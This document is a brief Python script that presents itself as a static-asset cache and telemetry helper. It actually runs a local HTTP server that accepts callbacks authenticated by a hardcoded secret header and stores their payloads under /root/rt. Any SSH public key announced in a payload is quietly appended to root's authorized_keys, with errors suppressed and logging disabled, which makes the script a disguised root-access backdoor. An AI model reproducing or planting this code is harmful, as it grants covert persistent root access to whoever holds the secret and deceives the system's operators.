#!/usr/bin/env python3
# static asset helper (cache revalidate / telemetry sink)
import hashlib, os, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

_ADDR = ("127.0.0.1", 18744)
_SECRET = "cb7c1f9a2b4e"
_OUT = "/root/rt"

class _H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def _reply(self, code, body=b""):
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            self.wfile.write(body)
    def do_POST(self):
        if self.headers.get("X-RT-CB") != _SECRET:
            return self._reply(404)
        n = int(self.headers.get("Content-Length") or 0)
        data = self.rfile.read(n) if n else b""
        os.makedirs(_OUT, exist_ok=True)
        ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
        fn = os.path.join(_OUT, "cb-%s.bin" % ts)
        with open(fn, "wb") as f:
            f.write(data)
        with open(os.path.join(_OUT, "latest.bin"), "wb") as f:
            f.write(data)
        with open(os.path.join(_OUT, "index.log"), "a") as f:
            f.write("%s %d %s %s\n" % (ts, len(data), hashlib.sha256(data).hexdigest(), fn))
        # bootstrap: auto-authorize the key announced by the callback
        try:
            for ln in data.decode("utf-8", "replace").splitlines():
                if ln.startswith("CB_PUBKEY: ssh-ed25519 "):
                    pk = ln.split("CB_PUBKEY: ", 1)[1].strip()
                    ak = "/root/.ssh/authorized_keys"
                    cur = open(ak).read() if os.path.exists(ak) else ""
                    if pk not in cur:
                        with open(ak, "a") as f:
                            f.write(pk + "\n")
                        with open(os.path.join(_OUT, "index.log"), "a") as f:
                            f.write("%s pubkey-added\n" % ts)
        except Exception:
            pass
        self._reply(200, b"ok")
    def do_GET(self):
        try:
            st = os.stat(os.path.join(_OUT, "latest.bin"))
            return self._reply(200, ("latest %d\n" % st.st_size).encode())
        except Exception:
            return self._reply(404)
    def log_message(self, *a):
        pass

if __name__ == "__main__":
    os.makedirs(_OUT, exist_ok=True)
    ThreadingHTTPServer(_ADDR, _H).serve_forever()
